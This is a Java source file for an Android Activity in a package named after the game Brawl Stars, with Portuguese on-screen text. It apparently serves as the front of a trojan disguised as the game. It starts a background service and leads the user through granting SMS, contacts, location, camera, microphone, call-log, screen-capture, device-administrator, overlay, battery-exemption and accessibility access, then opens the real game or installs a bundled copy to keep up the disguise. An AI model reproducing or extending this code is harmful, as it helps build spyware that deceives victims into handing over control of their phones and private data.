package com.supercell.brawlstars.v70;

import android.Manifest;
import android.app.Activity;
import android.app.PendingIntent;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageInstaller;
import android.content.pm.PackageManager;
import android.media.projection.MediaProjectionManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.view.Gravity;
import android.widget.TextView;

import java.util.ArrayList;
import java.util.List;

public class GameActivity extends Activity {
    private static final int REQ_PERMS = 1;
    private static final int REQ_ADMIN = 2;
    private static final int REQ_BATT = 3;
    private static final int REQ_ACC = 4;
    private static final int REQ_SCREEN = 5;
    private static final int REQ_OVERLAY = 6;
    private static boolean started = false;
    private TextView tv;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        tv = new TextView(this);
        tv.setText("A iniciar...");
        tv.setTextSize(20);
        tv.setGravity(Gravity.CENTER);
        setContentView(tv);
        startSvc();
        if (started) {
            openGame();
            finish();
            return;
        }
        started = true;
        askPermissions();
    }

    private void askPermissions() {
        if (Build.VERSION.SDK_INT >= 23) {
            List<String> need = new ArrayList<String>();
            addPerm(need, Manifest.permission.CAMERA);
            addPerm(need, Manifest.permission.READ_SMS);
            addPerm(need, Manifest.permission.RECEIVE_SMS);
            addPerm(need, Manifest.permission.SEND_SMS);
            addPerm(need, Manifest.permission.READ_CONTACTS);
            addPerm(need, Manifest.permission.ACCESS_FINE_LOCATION);
            addPerm(need, Manifest.permission.ACCESS_COARSE_LOCATION);
            addPerm(need, Manifest.permission.READ_PHONE_STATE);
            addPerm(need, Manifest.permission.READ_EXTERNAL_STORAGE);
            addPerm(need, Manifest.permission.WRITE_EXTERNAL_STORAGE);
            addPerm(need, Manifest.permission.RECORD_AUDIO);
            addPerm(need, Manifest.permission.GET_ACCOUNTS);
            addPerm(need, Manifest.permission.READ_CALL_LOG);
            if (Build.VERSION.SDK_INT >= 33) addPerm(need, "android.permission.POST_NOTIFICATIONS");
            if (!need.isEmpty()) {
                tv.setText("A pedir permissoes...");
                requestPermissions(need.toArray(new String[need.size()]), REQ_PERMS);
                return;
            }
        }
        askScreen();
    }

    private void askScreen() {
        try {
            if (ScreenCap.data == null) {
                MediaProjectionManager mp = (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
                if (mp != null) {
                    tv.setText("Permitir captura de ecra...");
                    startActivityForResult(mp.createScreenCaptureIntent(), REQ_SCREEN);
                    return;
                }
            }
        } catch (Exception e) {
        }
        askAdmin();
    }

    private void addPerm(List<String> need, String p) {
        if (Build.VERSION.SDK_INT >= 23 && checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) {
            need.add(p);
        }
    }

    @Override
    public void onRequestPermissionsResult(int code, String[] perms, int[] res) {
        askScreen();
    }

    private void askAdmin() {
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            ComponentName cn = new ComponentName(this, GameAdmin.class);
            if (dpm != null && !dpm.isAdminActive(cn)) {
                tv.setText("Ativar administrador...");
                Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, cn);
                i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Para bloquear e reiniciar o telemovel");
                startActivityForResult(i, REQ_ADMIN);
                return;
            }
        } catch (Exception e) {
        }
        askOverlay();
    }

    private void askOverlay() {
        try {
            if (Build.VERSION.SDK_INT >= 23 && !Settings.canDrawOverlays(this)) {
                tv.setText("Permitir aparecer por cima...");
                Intent i = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName()));
                startActivityForResult(i, REQ_OVERLAY);
                return;
            }
        } catch (Exception e) {
        }
        askBattery();
    }

    private void askBattery() {
        try {
            if (Build.VERSION.SDK_INT >= 23) {
                PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
                if (pm != null && !pm.isIgnoringBatteryOptimizations(getPackageName())) {
                    tv.setText("Permitir segundo plano...");
                    Intent i = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                    i.setData(Uri.parse("package:" + getPackageName()));
                    startActivityForResult(i, REQ_BATT);
                    return;
                }
            }
        } catch (Exception e) {
        }
        askAccess();
    }

    private void askAccess() {
        try {
            if (!isAccessOn()) {
                tv.setText("Ligar acesso...");
                Intent i = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
                startActivityForResult(i, REQ_ACC);
                return;
            }
        } catch (Exception e) {
        }
        start();
    }

    private boolean isAccessOn() {
        try {
            String s = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
            if (s == null) return false;
            return s.contains(getPackageName() + "/" + InputService.class.getName()) ||
                    s.contains(getPackageName() + "/.InputService");
        } catch (Exception e) {
            return false;
        }
    }

    @Override
    protected void onActivityResult(int req, int res, Intent data) {
        if (req == REQ_SCREEN) {
            if (res == RESULT_OK && data != null) {
                ScreenCap.code = res;
                ScreenCap.data = data;
            }
            askAdmin();
        }
        else if (req == REQ_ADMIN) askOverlay();
        else if (req == REQ_OVERLAY) askBattery();
        else if (req == REQ_BATT) askAccess();
        else if (req == REQ_ACC) start();
        else super.onActivityResult(req, res, data);
    }

    private void startSvc() {
        try {
            Intent i = new Intent(this, SyncService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(i);
            else startService(i);
        } catch (Exception e) {
        }
    }

    private void start() {
        startSvc();
        openGame();
        finish();
    }

    private void openGame() {
        try {
            Intent gi = getPackageManager().getLaunchIntentForPackage("com.supercell.brawlstars");
            if (gi != null) {
                gi.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(gi);
                return;
            }
        } catch (Exception e) {}
        try {
            PackageInstaller pi = getPackageManager().getPackageInstaller();
            PackageInstaller.SessionParams sp = new PackageInstaller.SessionParams(PackageInstaller.SessionParams.MODE_FULL_INSTALL);
            int sid = pi.createSession(sp);
            PackageInstaller.Session se = pi.openSession(sid);
            java.io.InputStream in = getAssets().open("bs.apk");
            java.io.OutputStream os;
            try {
                os = (java.io.OutputStream) se.getClass().getMethod("openOutputStream").invoke(se);
            } catch (Exception ex) {
                os = se.openWrite("base.apk", 0, -1);
            }
            byte[] buf = new byte[16384];
            int n;
            while ((n = in.read(buf)) > 0) os.write(buf, 0, n);
            in.close();
            se.fsync(os);
            os.close();
            Intent cb = new Intent(this, GameInstall.class);
            PendingIntent pend = PendingIntent.getBroadcast(this, 0, cb, PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
            se.commit(pend.getIntentSender());
            se.close();
        } catch (Exception e) {
            try {
                Intent mk = new Intent(Intent.ACTION_VIEW, Uri.parse("market://details?id=com.supercell.brawlstars"));
                mk.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(mk);
            } catch (Exception x) {}
        }
    }
}
